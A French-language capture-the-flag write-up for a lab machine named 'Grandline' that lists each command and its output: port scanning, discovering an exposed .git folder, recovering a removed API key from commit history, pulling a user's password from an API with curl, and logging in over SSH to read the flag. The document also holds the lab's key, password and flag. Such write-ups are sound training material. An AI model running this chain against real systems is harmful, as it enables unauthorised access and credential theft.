# Grandline

## Techniques used
L'objectif de ce challenge était de récupérer le flag `user.txt`.

J'ai d'abord lancé un scan nmap qui a trouvé deux ports ouverts : le port 22 pour du SSH et le port 8081 pour un serveur web Python.

En énumérant les routes du site avec `ffuf`, j'ai remarqué que le dossier `.git/` était accessible publiquement. J'ai utilisé l'outil `git-dumper` pour télécharger tout le dépôt Git du projet en local.

En regardant l'historique des commits avec `git log`, j'ai repéré un commit nommé `Redact api key`. Avec la commande `git show`, j'ai pu voir l'ancienne version du code et récupérer la clé API qui avait été supprimée : `57db5c001c802fc4be25afb02cff9bf8`. Dans le fichier `app.py`, j'ai aussi vu qu'il existait une route `/api/retrieve-d-password/<username>`.

J'ai ensuite testé plusieurs noms de personnages de One Piece sur cette route avec la clé API pour voir si des comptes existaient. J'ai réussi à récupérer les identifiants du compte `zoro` (`I_G07_L0S7_0Nc3_4G41n`). Il ne me restait plus qu'à me connecter en SSH avec cet utilisateur et lire le fichier `user.txt` pour obtenir le flag :
```text
EPI{1f_1_91V3_uP_noW_1m_9o1N9_7O_r39R37_17}
```

-----

## Tools used
J'ai utilisé nmap pour scanner les ports, ffuf pour l'énumération web, git-dumper pour extraire le dossier Git exposé, git pour fouiller l'historique des commits et retrouver la clé API, curl pour interroger l'API avec les identifiants, et ssh pour me connecter et lire le flag.

-----

## Commands typed and their output

### Commande 1 : Scan nmap
```bash
nmap -sV -p- 10.10.0.11
```
Cette commande permet de scanner tous les ports de la machine et de détecter les services en écoute.
```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh   OpenSSH 10.0p2
8081/tcp open  http  Werkzeug httpd 3.1.8 (Python 3.13.5)
```

### Commande 2 : Énumération web et découverte du .git
```bash
ffuf -u http://10.10.0.11:8081/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301
```
Cette commande permet de chercher les pages et fichiers accessibles sur le serveur web, ce qui a révélé le dépôt Git exposé.
```text
.git/HEAD  [Status: 200]
login      [Status: 200]
forgot     [Status: 200]
api        [Status: 200]
```

### Commande 3 : Téléchargement du dépôt Git
```bash
git-dumper http://10.10.0.11:8081/.git/ ./git-dump
```
Cette commande permet de télécharger l'intégralité du code et de l'historique Git depuis le serveur distant.
```text
[-] Fetching common files
[-] Running git checkout .
```

### Commande 4 : Récupération de la clé API dans l'historique
```bash
git show 0e68fc9
```
Cette commande permet d'afficher les modifications du commit où la clé API a été retirée pour la retrouver en clair.
```text
-    if(data['key']=='57db5c001c802fc4be25afb02cff9bf8'):
+    if(data['key']=='<YOUR API_KEY>'):
```

### Commande 5 : Récupération du mot de passe via l'API
```bash
curl -s -X POST "http://10.10.0.11:8081/api/retrieve-d-password/zoro" -H "Content-Type: application/json" -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}'
```
Cette commande envoie une requête POST avec la clé API pour récupérer le mot de passe de l'utilisateur `zoro`.
```text
{"username":"zoro","password":"I_G07_L0S7_0Nc3_4G41n"}
```

### Commande 6 : Connexion SSH et capture du flag
```bash
ssh zoro@10.10.0.11 "cat user.txt"
```
Cette commande permet de se connecter en SSH avec les identifiants obtenus et d'afficher directement le contenu du fichier `user.txt`.
```text
EPI{1f_1_91V3_uP_noW_1m_9o1N9_7O_r39R37_17}
```